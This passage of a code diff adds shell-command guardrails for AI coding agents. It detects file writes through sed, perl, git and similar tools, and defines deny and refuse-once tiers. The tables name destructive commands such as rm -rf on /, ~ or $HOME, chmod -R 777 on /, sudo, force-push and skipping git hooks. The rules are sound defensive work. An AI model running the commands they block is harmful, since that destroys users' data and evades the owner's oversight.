+ /** sed / gsed: `-i[SUFFIX]` (BSD `-i ''`), `--in-place`; `-e` / `-f` supply the script. */
+ function sedFlag(a, next) {
+   if (/^--in-place(=|$)/.test(a)) return "in-place";
+   if (/^--(expression|file)=/.test(a)) return "script";
+   if (a === "--expression" || a === "--file") return "script+1";
+   const m = /^-[A-Za-z]*?([ief])/.exec(a);
+   if (!m) return null;
+   if (m[1] === "i") return a.endsWith("i") && next === "" ? "in-place+1" : "in-place";
+   return a.endsWith(m[1]) ? "script+1" : "script";
+ }
+
+ /** perl / ruby: `-i[SUFFIX]` in a cluster (`-pi`); `-e` / `-E` supply the script. */
+ function perlFlag(a) {
+   if (a.startsWith("--")) return null;
+   for (let k = 1; k < a.length; k++) {
+     const c = a[k];
+     if (c === "i") return "in-place";
+     if (c === "e" || c === "E") return k === a.length - 1 ? "script+1" : "script";
+     // `-l` / `-0` take only octal digits; the others take the rest of the cluster.
+     if (c === "l" || c === "0") k += a.slice(k + 1).match(/^[0-7]*/)[0].length;
+     else if ("IMmFx".includes(c)) return null;
+   }
+   return null;
+ }
+
+ /** awk / gawk: `-i inplace`; `-f` / `-e` supply the program; `-v`, `-F` take a value. */
+ function awkFlag(a, next) {
+   if (a === "-i") return next === "inplace" ? "in-place+1" : "value";
+   if (a === "-f" || a === "-e" || a === "--file" || a === "--source") return "script+1";
+   if (a === "-v" || a === "-F") return "value";
+   return null;
+ }
+
+ /** Operands a formatter writes when one of `flags` is given; `values` take the next word. */
+ function fixerTargets(args, flags, values) {
+   if (!args.some((a) => flags.includes(a))) return null;
+   const out = [];
+   for (let i = 0; i < args.length; i++) {
+     const a = args[i];
+     if (a === "--") {
+       out.push(...args.slice(i + 1));
+       break;
+     }
+     if (!a.startsWith("-")) out.push(a);
+     else if (values.has(a)) i++;
+   }
+   return out;
+ }
+
+ const PRETTIER_VALUE_OPTS = new Set([
+   "--config",
+   "--ignore-path",
+   "--plugin",
+   "--parser",
+   "--log-level",
+   "--cache-location",
+   "--cache-strategy",
+   "--stdin-filepath",
+   "--print-width",
+   "--tab-width",
+ ]);
+ const ESLINT_VALUE_OPTS = new Set([
+   "-c",
+   "--config",
+   "-f",
+   "--format",
+   "-o",
+   "--output-file",
+   "--ext",
+   "--rule",
+   "--parser",
+   "--plugin",
+   "--ignore-path",
+   "--ignore-pattern",
+   "--max-warnings",
+   "--cache-location",
+   "--fix-type",
+ ]);
+ const YQ_VALUE_OPTS = new Set([
+   "-o",
+   "--output-format",
+   "-p",
+   "--input-format",
+   "-I",
+   "--indent",
+   "-s",
+   "--split-exp",
+   "--front-matter",
+ ]);
+
+ /** yq: `-i` / `--inplace`; files follow the expression (`yq eval -i EXPR FILE`). */
+ function yqTargets(args) {
+   if (!args.some((a) => a === "-i" || /^--inplace(=|$)/.test(a))) return null;
+   const rest = ["e", "eval", "ea", "eval-all"].includes(args[0]) ? args.slice(1) : args;
+   let expression = false;
+   const pos = [];
+   for (let i = 0; i < rest.length; i++) {
+     const a = rest[i];
+     if (a === "--expression") {
+       expression = true;
+       i++;
+     } else if (a.startsWith("--expression=")) expression = true;
+     else if (!a.startsWith("-")) pos.push(a);
+     else if (YQ_VALUE_OPTS.has(a)) i++;
+   }
+   if (!expression) pos.shift();
+   return pos;
+ }
+
+ /** cp / mv: the target is an option value (`-t DIR`) the table does not name. */
+ function hasTargetDir(args) {
+   return args.some((a) => a === "-t" || a.startsWith("--target-directory"));
+ }
+
+ /** git: `apply` (its files are in the patch body) and `checkout -- <file>`, via `parseGit`. */
+ function gitTargets(args, words) {
+   const g = parseGit(words);
+   if (!g) return null;
+   if (g.sub === "apply") {
+     const report = ["--check", "--stat", "--numstat", "--summary"].some((o) => g.long.has(o));
+     return report && !g.long.has("--apply") ? null : "patch-body";
+   }
+   if (g.sub !== "checkout") return null;
+   const end = words.indexOf("--");
+   return end > 0 ? words.slice(end + 1) : null;
+ }
+
+ /**
+  * The commands known to write files: the only ones the "may edit files" advice names. bkit
+  * owns the list; it is not extensible. Each entry is keyed by program and gives `form`, the
+  * flag or form that makes it write, and `read(args, words)`, which returns the target words,
+  * null when this call writes nothing, or a reason code when the targets are not on the command
+  * line. `force` names a target whatever its extension; otherwise only source and agent-read
+  * files count, so `cp a.png b.png` and `tee out.txt` stay quiet. The `>` and `>>` redirects
+  * of any command are writers too (`shellEditTargets`). Every other command is silent: script
+  * runners (`node`, `python3`) are never read. `prettier` and `eslint` are also matched behind
+  * `npx`, `pnpm exec`, `pnpm dlx`, `yarn` and `bunx` (`unwrapRunner`).
+  */
+ const KNOWN_WRITERS = {
+   sed: { form: "-i", force: true, read: (args) => inPlaceOperands(args, sedFlag) },
+   gsed: { form: "-i", force: true, read: (args) => inPlaceOperands(args, sedFlag) },
+   perl: { form: "-i", force: true, read: (args) => inPlaceOperands(args, perlFlag) },
+   ruby: { form: "-i", force: true, read: (args) => inPlaceOperands(args, perlFlag) },
+   awk: { form: "-i inplace", force: true, read: (args) => inPlaceOperands(args, awkFlag) },
+   gawk: { form: "-i inplace", force: true, read: (args) => inPlaceOperands(args, awkFlag) },
+   tee: { form: "its file operands", force: false, read: (args) => operands(args) },
+   cp: {
+     form: "its last operand",
+     force: false,
+     read: (args) => {
+       if (hasTargetDir(args)) return "unresolved-target";
+       const ops = operands(args);
+       return ops.length > 1 ? ops.slice(-1) : null;
+     },
+   },
+   mv: {
+     form: "both operands",
+     force: false,
+     read: (args) =>
+       hasTargetDir(args) ? "unresolved-target" : operands(args).length > 1 ? operands(args) : null,
+   },
+   patch: {
+     form: "any call but a dry run",
+     read: (args) => (args.some((a) => /^(--dry-run|--check|-C)$/.test(a)) ? null : "patch-body"),
+   },
+   git: { form: "apply, checkout -- <file>", force: true, read: gitTargets },
+   prettier: {
+     form: "--write or -w",
+     force: true,
+     read: (args) => fixerTargets(args, ["--write", "-w"], PRETTIER_VALUE_OPTS),
+   },
+   eslint: {
+     form: "--fix",
+     force: true,
+     read: (args) => fixerTargets(args, ["--fix"], ESLINT_VALUE_OPTS),
+   },
+   yq: { form: "-i or --inplace", force: true, read: yqTargets },
+   dd: {
+     form: "of=FILE",
+     force: false,
+     read: (args) => {
+       const out = args.filter((a) => a.startsWith("of=")).map((a) => a.slice(3));
+       return out.length > 0 ? out : null;
+     },
+   },
+ };
+
+ /** The tool a package runner starts (`npx -y prettier@3 …` -> `prettier …`), else `words`. */
+ function unwrapRunner(words) {
+   const p = (words[0] || "").replace(/^.*\//, "");
+   let rest;
+   if (p === "npx" || p === "bunx") rest = words.slice(1);
+   else if (p === "pnpm" && (words[1] === "exec" || words[1] === "dlx")) rest = words.slice(2);
+   else if (p === "yarn")
+     rest = ["exec", "dlx"].includes(words[1]) ? words.slice(2) : words.slice(1);
+   else return words;
+   let i = 0;
+   while (i < rest.length && rest[i].startsWith("-")) i += /^(-p|--package)$/.test(rest[i]) ? 2 : 1;
+   rest = rest.slice(i);
+   return rest.length > 0 ? [rest[0].replace(/(.)@[^/]*$/, "$1"), ...rest.slice(1)] : rest;
+ }
+
+ /** Record what one parsed command writes, from its redirects and `KNOWN_WRITERS`. */
+ function addCommandEdits(st, c, cwd) {
+   for (const t of c.redirects) if (!t.startsWith("&")) addWordTarget(st, c, t, cwd, false);
+   const words = unwrapRunner(c.words);
+   const program = (words[0] || "").replace(/^.*\//, "");
+   if (!Object.hasOwn(KNOWN_WRITERS, program) || c.dyn.includes(words[0])) return;
+   const writer = KNOWN_WRITERS[program];
+   const hit = writer.read(words.slice(1), words);
+   if (hit === null) return;
+   // A reason code, or operands `xargs` extends from its input: no file can be named.
+   if (typeof hit === "string") st.uncertain.add(hit);
+   else if (c.prefix.some((w) => w.replace(/^.*\//, "") === "xargs"))
+     st.uncertain.add("unresolved-target");
+   else for (const w of hit) addWordTarget(st, c, w, cwd, writer.force);
+ }
+
+ const EVIDENCE_REASONS = {
+   "unresolved-directory": "the working directory is not a literal path",
+   "unresolved-target": "a target path is computed, not literal, or a directory",
+   "patch-body": "a patch names its files in its body, which is not read",
+ };
+ const LIMIT_REASONS = {
+   "command-size": "the command is longer than 256 KiB",
+   depth: "nesting is deeper than 3 levels",
+   "target-count": "more than 64 targets",
+   deadline: "analysis took longer than 200 ms",
+ };
+
+ /**
+  * Edit evidence for a shell command: `{ targets, uncertain, limit }`. Each parsed command
+  * in `cmds` is matched against its redirects and `KNOWN_WRITERS`; nothing else counts.
+  * `targets` are ordered unique paths (workspace-relative where inside it), `uncertain` lists
+  * reason codes for writes whose targets cannot be named, and `limit` is the first analysis
+  * limit reached (the targets found before it are kept). A literal `cd` moves the directory
+  * relative targets resolve against, within its own subshell scope. A command that matches no
+  * writer returns empty `targets` and `uncertain` and a null `limit`.
+  *
+  * Quiet on `> /dev/null`, `>> "$GITHUB_ENV"`, `mktemp` handoff files and log capture.
+  * `st` is the `newEvidence(ctx)` state `shellCommands` filled while it parsed `cmds`.
+  */
+ function shellEditTargets(cmds, st) {
+   // The directory of each scope: a scope starts in its parent's directory.
+   const cwds = new Map();
+   for (const c of cmds) {
+     if (evidenceExpired(st)) break;
+     let cwd = st.baseCwd;
+     for (const id of c.scope) {
+       if (cwds.has(id)) cwd = cwds.get(id);
+       else cwds.set(id, cwd);
+     }
+     if (c.program === "cd" || c.program === "pushd" || c.program === "popd") {
+       const arg = c.program === "popd" ? undefined : operands(c.words.slice(1))[0];
+       const known = arg !== undefined && arg !== "-" && !c.dyn.includes(arg);
+       cwds.set(c.scope[c.scope.length - 1], known ? resolveCwd(cwd, arg) : null);
+     }
+     addCommandEdits(st, c, cwd);
+   }
+   return { targets: st.targets, uncertain: [...st.uncertain], limit: st.limit };
+ }
+
+ /** True when the evidence has anything to report. */
+ function hasEditEvidence(ev) {
+   return Boolean(ev) && (ev.targets.length > 0 || ev.uncertain.length > 0 || Boolean(ev.limit));
+ }
+
+ /** Shared advisory string, identical on every host. */
+ function shellEditAdvisory(ev) {
+   const named = ev.targets.length > 0;
+   // The introduction counts against the host's response budget, so it names only as many
+   // targets as fit a fixed character cap; the per-file blocks carry the full list.
+   const shown = [];
+   let used = 0;
+   for (const t of ev.targets) {
+     if (shown.length > 0 && used + JSON.stringify(t).length > 200) break;
+     shown.push(JSON.stringify(t));
+     used += JSON.stringify(t).length + 2;
+   }
+   const more = ev.targets.length - shown.length;
+   const lines = [
+     named
+       ? `bkit guardrails: this command edits files through the shell (targets: ${shown.join(", ")}${more > 0 ? ` and ${more} more` : ""}). The command is allowed.`
+       : "bkit guardrails: this command may edit files through the shell. The command is allowed.",
+     "Pre-edit gates see only the edit and write tools, so a shell edit gets past every one of them.",
+   ];
+   if (ev.uncertain.length > 0) {
+     lines.push(
+       `Some targets cannot be determined (${ev.uncertain.map((r) => EVIDENCE_REASONS[r] || r).join("; ")}). The authoring rules in .bkit/authoring.md still apply to every file this command may write.`,
+     );
+   }
+   if (ev.limit) {
+     lines.push(
+       `Analysis limit reached (${LIMIT_REASONS[ev.limit] || ev.limit}); the targets listed were found before it, and later ones were not examined.`,
+     );
+   }
+   lines.push(
+     "Use the edit or write tool instead.",
+     "If this is one of the exceptions in .agents/rules.md (generating files from a script, a bulk mechanical rewrite, or appending a log line to your own step output file with `>>`), proceed.",
+   );
+   return lines.join("\n");
+ }
+
+ // --- Shell deny tier: identical in every host's guardrails hook (bkit renders it from one
+ // source). Reads the parsed commands `shellCommands` (`guardrails-cmd.js`) returns, and
+ // splits their words with `operands` from the same file.
+ //
+ // git commands are classified by their parsed words — subcommand, flag set (any order,
+ // short clusters such as `-fdx` expanded), positionals, `+refspec` — never by a literal
+ // prefix, so `git reset -q --hard` and `git push origin +dev` land in the same tier as
+ // `git reset --hard` and `git push --force`.
+
+ /**
+  * Declarative deny-tier rule table shared by runtime `denyRule` and install-time
+  * `.bkit/core/engine/install/shell-permissions.ts`.
+  */
+ function shellDenyTable() {
+   return [
+     {
+       id: "force-push",
+       kind: "git",
+       sub: "push",
+       longFlags: ["--force", "--force-with-lease", "--force-if-includes"],
+       shortFlags: ["f"],
+       clusterPrefixes: ["u", "v", "q", "n", "d", "4", "6"],
+       refspecPrefix: "+",
+       what: "git force-push",
+       fix: "NEVER force-push (--force, --force-with-lease, --force-if-includes, -f or a +refspec). Use a normal push.",
+     },
+     {
+       id: "no-verify",
+       kind: "git-no-verify",
+       longFlag: "--no-verify",
+       commitSub: "commit",
+       commitShortFlag: "n",
+       envAssign: "HUSKY=0",
+       configKey: "core.hookspath",
+       what: "skipping git hooks",
+       fix: "NEVER skip git hooks (--no-verify, commit -n, HUSKY=0, core.hooksPath). Fix what the hook reports.",
+     },
+     {
+       id: "privileged",
+       kind: "priv",
+       programs: ["sudo", "doas"],
+       what: "privilege escalation",
+       fix: "NEVER run a command as root (sudo, doas). Ask the user to run the step.",
+     },
+     {
+       id: "package-publish",
+       kind: "program-ops",
+       programs: ["pnpm", "npm", "bun"],
+       operand: "publish",
+       what: "package publish",
+       fix: "NEVER publish a package from a run. Ask the user to publish it.",
+     },
+     {
+       id: "gh-repo-delete",
+       kind: "gh-ops",
+       program: "gh",
+       subcommands: ["repo delete"],
+       what: "gh repo delete",
+       fix: "NEVER delete a repository from a run.",
+     },
+     {
+       id: "text-ceiling-raise",
+       kind: "words",
+       heads: ["bkit:text:ceiling"],
+       subwords: ["raise"],
+       commands: ["pnpm bkit:text:ceiling raise"],
+       what: "raising the text ceiling",
+       fix: "NEVER raise the text ceiling. Cut words instead.",
+     },
+     {
+       id: "manage-end",
+       kind: "words",
+       heads: ["bkit", "cli.js", "cli.ts"],
+       subwords: ["manage", "end"],
+       commands: ["bkit manage end", "pnpm bkit manage end"],
+       what: "bkit manage end",
+       fix: "NEVER end a manage run from the shell. The owner ends it.",
+     },
+     {
+       id: "root-delete",
+       kind: "rm-root",
+       program: "rm",
+       shortAll: [["r", "R"], ["f"]],
+       longAll: [["--recursive"], ["--force"]],
+       flagClusters: ["-rf", "-fr"],
+       rootGlobs: ["/*", "~", "~/*", "$HOME", "$HOME/*", "${HOME}", "${HOME}/*"],
+       what: "recursive delete of a filesystem root",
+       fix: "NEVER run rm -rf against /, ~, or $HOME. Narrow the path to the target directory.",
+     },
+     {
+       id: "root-chmod",
+       kind: "chmod-root",
+       program: "chmod",
+       shortFlags: ["R"],
+       longFlags: ["--recursive"],
+       sampleMode: "777",
+       rootPath: "/",
+       what: "world-writable chmod -R on the filesystem root",
+       fix: "NEVER make the filesystem root world-writable.",
+     },
+   ];
+ }
+
+ const SHELL_DENY_TABLE = shellDenyTable();
+
+ /** git global options that take the next word as their value (`git -C dir push`). */
+ const GIT_GLOBAL_VALUE_OPTS = new Set([
+   "-C",
+   "-c",
+   "--git-dir",
+   "--work-tree",
+   "--namespace",
+   "--config-env",
+   "--super-prefix",
+   "--attr-source",
+ ]);
+
+ /**
+  * Per subcommand, the options that take a value: `short` letters consume the rest of their
+  * cluster or the next word, `long` names consume the next word when written without `=`.
+  * A value is never read as a flag or a positional (`git commit -m "drop -n"`).
+  */
+ const GIT_VALUE_OPTS = {
+   push: { short: "o", long: ["--push-option", "--repo", "--receive-pack", "--exec"] },
+   clean: { short: "e", long: ["--exclude"] },
+   checkout: { short: "bB", long: ["--orphan"] },
+   restore: { short: "s", long: ["--source"] },
+   rebase: { short: "xsXC", long: ["--onto", "--exec", "--strategy", "--strategy-option"] },
+   commit: {
+     short: "mFCct",
+     long: [
+       "--message",
+       "--file",
+       "--author",
+       "--date",
+       "--reuse-message",
+       "--reedit-message",
+       "--fixup",
+       "--squash",
+       "--template",
+       "--cleanup",
+       "--trailer",
+     ],
+   },
+ };
+
+ /**
+  * A git invocation's parsed words, or null when `words` does not run git:
+  * `{ sub, long: Set<"--name">, short: Set<letter>, args: string[], dashdash: boolean }`. Words
+  * after `--` are positionals; `dashdash` says a `--` was present.
+  */
+ function parseGit(words) {
+   if ((words[0] || "").replace(/^.*\//, "") !== "git") return null;
+   let i = 1;
+   while (i < words.length && words[i].startsWith("-")) {
+     i += GIT_GLOBAL_VALUE_OPTS.has(words[i]) ? 2 : 1;
+   }
+   const sub = words[i];
+   if (!sub) return null;
+   const spec = GIT_VALUE_OPTS[sub] || { short: "", long: [] };
+   const long = new Set();
+   const short = new Set();
+   const args = [];
+   let positionalOnly = false;
+   let dashdash = false;
+   for (let j = i + 1; j < words.length; j++) {
+     const w = words[j];
+     if (positionalOnly || w === "-" || !w.startsWith("-")) {
+       args.push(w);
+     } else if (w === "--") {
+       positionalOnly = true;
+       dashdash = true;
+     } else if (w.startsWith("--")) {
+       const name = w.split("=")[0];
+       long.add(name);
+       if (!w.includes("=") && spec.long.includes(name)) j++;
+     } else {
+       for (let k = 1; k < w.length; k++) {
+         short.add(w[k]);
+         if (spec.short.includes(w[k])) {
+           if (k === w.length - 1) j++;
+           break;
+         }
+       }
+     }
+   }
+   return { sub, long, short, args, dashdash };
+ }
+
+ /** `{ id, what, fix }` when a parsed command's words match a git rule in `SHELL_DENY_TABLE`, else null. */
+ function gitDenyRule(words) {
+   const g = parseGit(words);
+   if (!g) return null;
+   for (const rule of SHELL_DENY_TABLE) {
+     if (rule.kind !== "git" || g.sub !== rule.sub) continue;
+     const hasLong = rule.longFlags.some((f) => g.long.has(f));
+     const hasShort = rule.shortFlags.some((f) => g.short.has(f));
+     const hasRefspec = rule.refspecPrefix && g.args.some((a) => a.startsWith(rule.refspecPrefix));
+     if (hasLong || hasShort || hasRefspec) {
+       return { id: rule.id, what: rule.what, fix: rule.fix };
+     }
+   }
+   return null;
+ }
+
+ /** The values of git's global `-c key=value` and `--config-env=key=env` options before the subcommand. */
+ function gitGlobalConfigs(words) {
+   const out = [];
+   let i = 1;
+   while (i < words.length && words[i].startsWith("-")) {
+     if (words[i] === "-c" && i + 1 < words.length) out.push(words[i + 1]);
+     else if (words[i].startsWith("--config-env=")) out.push(words[i].slice("--config-env=".length));
+     i += GIT_GLOBAL_VALUE_OPTS.has(words[i]) ? 2 : 1;
+   }
+   return out;
+ }
+
+ /** Whether a parsed command skips git hooks, per the `git-no-verify` row of `SHELL_DENY_TABLE`. */
+ function skipsGitHooks(rule, c, g) {
+   if (!g) return false;
+   if (g.long.has(rule.longFlag)) return true;
+   if (g.sub === rule.commitSub && g.short.has(rule.commitShortFlag)) return true;
+   if (c.prefix.includes(rule.envAssign)) return true;
+   const isKey = (w) => w.split("=")[0].toLowerCase() === rule.configKey;
+   if (gitGlobalConfigs(c.words).some(isKey)) return true;
+   return g.sub === "config" && g.args.some(isKey);
+ }
+
+ /** Whether one of the first words runs a `head` of a `words` row followed by its `subwords`. */
+ function runsWords(rule, words) {
+   for (let i = 0; i < Math.min(words.length, 4); i++) {
+     if (!rule.heads.includes(words[i].replace(/^.*\//, ""))) continue;
+     if (rule.subwords.every((sw, k) => words[i + 1 + k] === sw)) return true;
+   }
+   return false;
+ }
+
+ /**
+  * `{ id, what, fix }` when a parsed command matches a non-force-push, non-root row of
+  * `SHELL_DENY_TABLE` (skipped hooks, privilege escalation, publish, repo delete, the two
+  * `bkit` admin commands), else null.
+  */
+ function hardRule(c) {
+   const g = parseGit(c.words);
+   const ops = operands(c.words.slice(1), VALUE_OPTIONS[c.program]);
+   for (const rule of SHELL_DENY_TABLE) {
+     let hit = false;
+     if (rule.kind === "git-no-verify") hit = skipsGitHooks(rule, c, g);
+     else if (rule.kind === "priv") {
+       hit = rule.programs.some(
+         (p) => c.program === p || c.prefix.some((w) => w.replace(/^.*\//, "") === p),
+       );
+     } else if (rule.kind === "program-ops") {
+       hit = rule.programs.includes(c.program) && ops[0] === rule.operand;
+     } else if (rule.kind === "gh-ops") {
+       hit =
+         c.program === rule.program && rule.subcommands.includes(`${ops[0] || ""} ${ops[1] || ""}`);
+     } else if (rule.kind === "words") hit = runsWords(rule, c.words);
+     if (hit) return { id: rule.id, what: rule.what, fix: rule.fix };
+   }
+   return null;
+ }
+
+ /**
+  * A filesystem root an operand names: `/` (also `//`, `/.`), or `~`, `$HOME` or `${HOME}` bare
+  * or followed by such slashes and dots, with an optional trailing `*`.
+  */
+ const ROOT_OPERAND = /^(?:\/[/.]*|(?:~|\$HOME|\$\{HOME\})(?:\/[/.]*)?)\*?$/;
+
+ /** The system root itself: `/`, `//`, `/.`, `/*`. */
+ const SYSTEM_ROOT = /^\/[/.]*\*?$/;
+
+ /** A chmod mode that makes a file world-writable: octal `777` / `0777` / `666`, or `a+w` / `o=rwx`. */
+ function worldWritable(mode) {
+   if (/^[0-7]{3,4}$/.test(mode)) return /[2367]$/.test(mode);
+   return mode.split(",").some((clause) => /^[ugoa]*[ao][ugoa]*[+=][rwxXst]*w/.test(clause));
+ }
+
+ /** The short letters and long names of the options before `--`, and the operands, of `words`. */
+ function optionsAndOperands(words) {
+   const args = words.slice(1);
+   const end = args.includes("--") ? args.indexOf("--") : args.length;
+   const opts = args.slice(0, end).filter((w) => w.length > 1 && w.startsWith("-"));
+   return {
+     short: new Set(opts.filter((w) => w[1] !== "-").flatMap((w) => [...w.slice(1)])),
+     long: new Set(opts.filter((w) => w[1] === "-").map((w) => w.split("=")[0])),
+     operands: operands(args),
+   };
+ }
+
+ /**
+  * Deny tier — driven by `SHELL_DENY_TABLE` (which also generates Claude's settings.json deny
+  * rows and OpenCode's bash deny map). `cmds` are the parsed commands (`shellCommands`).
+  * `{ id, what, fix }` for a blocked command, else null.
+  */
+ function denyRule(cmds) {
+   for (const c of cmds) {
+     const denied = gitDenyRule(c.words);
+     if (denied) return denied;
+     const { short, long, operands: ops } = optionsAndOperands(c.words);
+     const hard = hardRule(c);
+     if (hard) return hard;
+     for (const rule of SHELL_DENY_TABLE) {
+       // rm with both -r and -f (-rf, -fr, -Rf, -r -f, --recursive --force) on /, ~ or $HOME
+       // itself. A path below them (~/projects/x) is not matched.
+       if (
+         rule.kind === "rm-root" &&
+         c.program === rule.program &&
+         rule.shortAll.every(
+           (group, idx) =>
+             group.some((ch) => short.has(ch)) || rule.longAll[idx].some((lf) => long.has(lf)),
+         ) &&
+         ops.some((o) => ROOT_OPERAND.test(o))
+       ) {
+         return { id: rule.id, what: rule.what, fix: rule.fix };
+       }
+       if (
+         rule.kind === "chmod-root" &&
+         c.program === rule.program &&
+         (rule.shortFlags.some((ch) => short.has(ch)) ||
+           rule.longFlags.some((lf) => long.has(lf))) &&
+         worldWritable(ops[0] || "") &&
+         ops.slice(1).some((o) => SYSTEM_ROOT.test(o))
+       ) {
+         return { id: rule.id, what: rule.what, fix: rule.fix };
+       }
+     }
+   }
+   return null;
+ }
+
+ // --- Shell tiers: shared across all five guardrails hooks (bkit renders them from one
+ // source). Each host maps a tier to its own output shape and wording. Needs `fs` and `path`
+ // in scope, `shellCommands` from `guardrails-cmd.js` (plus optional `shellEditTargets` from
+ // `guardrails-shell.js`), and `parseGit`, `runsWords` and `denyRule` from `guardrails-deny.js`,
+ // above it. Also holds the network-allowlist check for curl / wget and `webfetch`.
+
+ /** A pathspec naming the whole tree (or more): `.`, `./`, `..`, `:/`. */
+ const WHOLE_TREE_PATH = /^(?:\.\.?\/?|:\/\.?)$/;
+
+ /**
+  * Declarative tier table shared by runtime `classifyShell` and install-time
+  * `.bkit/core/engine/install/shell-permissions.ts`. `tier` is `lost-work` (hard-denied while
+  * work could be lost), `production` (the one ask), `refuse-once` or `allow`. A row with
+  * `backstop: false` generates no permission-file rule. The first row a command matches wins.
+  * A `lost-work` row is hard-denied while its work is at risk, a `cleanup` row is refused once
+  * then; with nothing at risk both run in a feature worktree and are refused once in the main
+  * checkout. `always` keeps a `lost-work` row at risk. `onlyIn` limits a row to one location.
+  * A failed or timed-out check counts as at risk, and so does an absent one, except that a
+  * row's `noCheckTier` is the tier of a call that carries no check at all.
+  */
+ const SHELL_TIER_TABLE = [
+   {
+     id: "git-reset-hard",
+     tier: "lost-work",
+     backstop: false,
+     kind: "git-sub",
+     sub: "reset",
+     flags: { long: ["--hard"] },
+     what: "git reset --hard",
+   },
+   {
+     id: "git-clean",
+     tier: "lost-work",
+     backstop: false,
+     kind: "git-clean",
+     sub: "clean",
+     forceShort: "f",
+     forceLong: "--force",
+     forced: true,
+     dryRunShort: "n",
+     dryRunLong: "--dry-run",
+     commonClusters: ["-fd", "-fdx"],
+     what: "git clean",
+   },
+   {
+     id: "git-checkout-tree",
+     tier: "lost-work",
+     backstop: false,
+     kind: "git-tree",
+     sub: "checkout",
+     canonical: "-- .",
+     what: "git checkout of the whole tree",
+   },
+   {
+     id: "git-restore-tree",
+     tier: "lost-work",
+     backstop: false,
+     kind: "git-tree",
+     sub: "restore",
+     canonical: ".",
+     stagedLong: "--staged",
+     stagedShort: "S",
+     worktreeLong: "--worktree",
+     worktreeShort: "W",
+     what: "git restore of the whole tree",
+   },
+   {
+     id: "git-checkout-file",
+     tier: "lost-work",
+     backstop: false,
+     kind: "git-path",
+     sub: "checkout",
+     needsDashdash: true,
+     what: "git checkout of a file",
+   },
+   {
+     id: "git-restore-file",
+     tier: "lost-work",
+     backstop: false,
+     kind: "git-path",
+     sub: "restore",
+     noCheckTier: "refuse-once",
+     unstageOnly: { long: "--staged", short: "S", worktreeLong: "--worktree", worktreeShort: "W" },
+     what: "git restore of a file",
+   },
+   {
+     id: "git-stash-drop",
+     tier: "lost-work",
+     always: true,
+     backstop: false,
+     kind: "git-sub",
+     sub: "stash",
+     arg0: ["drop", "clear"],
+     what: "git stash drop",
+   },
+   {
+     id: "git-worktree-remove-force",
+     tier: "lost-work",
+     backstop: false,
+     kind: "git-sub",
+     sub: "worktree",
+     arg0: ["remove"],
+     flags: { long: ["--force"], short: ["f"] },
+     what: "git worktree remove --force",
+   },
+   {
+     id: "git-branch-delete",
+     tier: "lost-work",
+     backstop: false,
+     kind: "git-sub",
+     sub: "branch",
+     flags: { short: ["D"] },
+     what: "git branch -D",
+   },
+   {
+     id: "git-stash-read",
+     tier: "allow",
+     backstop: false,
+     kind: "git-sub",
+     sub: "stash",
+     arg0: ["list", "show"],
+     what: "git stash list",
+   },
+   {
+     id: "git-clean-plain",
+     tier: "refuse-once",
+     cleanup: true,
+     backstop: false,
+     kind: "git-clean",
+     sub: "clean",
+     forceShort: "f",
+     forceLong: "--force",
+     forced: false,
+     dryRunShort: "n",
+     dryRunLong: "--dry-run",
+     commonClusters: [],
+     what: "git clean",
+   },
+   {
+     id: "git-restore",
+     tier: "refuse-once",
+     cleanup: true,
+     backstop: false,
+     kind: "git-sub",
+     sub: "restore",
+     unstageOnly: { long: "--staged", short: "S", worktreeLong: "--worktree", worktreeShort: "W" },
+     what: "git restore",
+   },
+   {
+     id: "git-reset",
+     tier: "refuse-once",
+     cleanup: true,
+     backstop: false,
+     kind: "git-sub",
+     sub: "reset",
+     what: "git reset",
+   },
+   {
+     id: "git-stash-push",
+     tier: "refuse-once",
+     cleanup: true,
+     backstop: false,
+     kind: "git-sub",
+     sub: "stash",
+     arg0: ["push", "save"],
+     bare: true,
+     what: "git stash push",
+   },
+   {
+     id: "git-switch",
+     tier: "refuse-once",
+     onlyIn: "main",
+     backstop: false,
+     kind: "git-switch",
+     sub: "switch",
+     what: "a branch switch in the main checkout",
+   },
+   {
+     id: "git-checkout-switch",
+     tier: "refuse-once",
+     onlyIn: "main",
+     backstop: false,
+     kind: "git-switch",
+     sub: "checkout",
+     what: "a branch switch in the main checkout",
+   },
+   {
+     id: "decisions-apply-owner",
+     tier: "allow",
+     backstop: false,
+     kind: "decisions-owner",
+     programs: ["bkit"],
+     cliScripts: ["cli.js", "cli.ts"],
+     subwords: ["decisions", "apply"],
+     flag: "--by=owner",
+     what: "bkit decisions apply --by=owner",
+   },
+   {
+     id: "git-stash",
+     tier: "refuse-once",
+     backstop: false,
+     kind: "git-sub",
+     sub: "stash",
+     what: "git stash",
+   },
+   {
+     id: "git-push",
+     tier: "refuse-once",
+     kind: "git-sub",
+     sub: "push",
+     globalOpts: true,
+     what: "git push",
+   },
+   {
+     id: "git-rebase-interactive",
+     tier: "refuse-once",
+     kind: "git-rebase",
+     sub: "rebase",
+     shortFlag: "i",
+     longFlag: "--interactive",
+     what: "git rebase -i",
+   },
+   {
+     id: "git-filter-branch",
+     tier: "refuse-once",
+     kind: "git-sub",
+     sub: "filter-branch",
+     colonOnly: true,
+     what: "git filter-branch",
+   },
+   {
+     id: "git-config-global",
+     tier: "refuse-once",
+     backstop: false,
+     kind: "git-sub",
+     sub: "config",
+     flags: { long: ["--global", "--system"] },
+     what: "git config --global",
+   },
+   {
+     id: "brew-install",
+     tier: "refuse-once",
+     kind: "program-ops",
+     programs: ["brew"],
+     operand: "install",
+     what: "brew install",
+   },
+   {
+     id: "global-install",
+     tier: "refuse-once",
+     backstop: false,
+     kind: "global-install",
+     programs: ["npm", "pnpm", "yarn", "bun"],
+     operands: ["install", "i", "add"],
+     flags: ["-g", "--global"],
+     what: "a global package install",
+   },
+   {
+     id: "supabase-db-reset",
+     tier: "refuse-once",
+     backstop: false,
+     kind: "words",
+     heads: ["supabase"],
+     subwords: ["db", "reset"],
+     what: "supabase db reset",
+   },
+   {
+     id: "docker-compose-down",
+     tier: "refuse-once",
+     backstop: false,
+     kind: "words",
+     heads: ["docker"],
+     subwords: ["compose", "down"],
+     what: "docker compose down",
+   },
+   {
+     id: "broad-kill",
+     tier: "refuse-once",
+     backstop: false,
+     kind: "kill",
+     programs: ["pkill", "killall"],
+     what: "a broad process kill",
+   },
+   {
+     id: "gh-pr-close",
+     tier: "refuse-once",
+     kind: "gh-ops",
+     program: "gh",
+     subcommands: ["pr close"],
+   },
+   {
+     id: "gh-release-delete",
+     tier: "production",
+     kind: "gh-ops",
+     program: "gh",
+     subcommands: ["release delete"],
+   },
+   {
+     id: "tests-jump",
+     tier: "refuse-once",
+     kind: "tests-jump",
+     programs: ["bkit"],
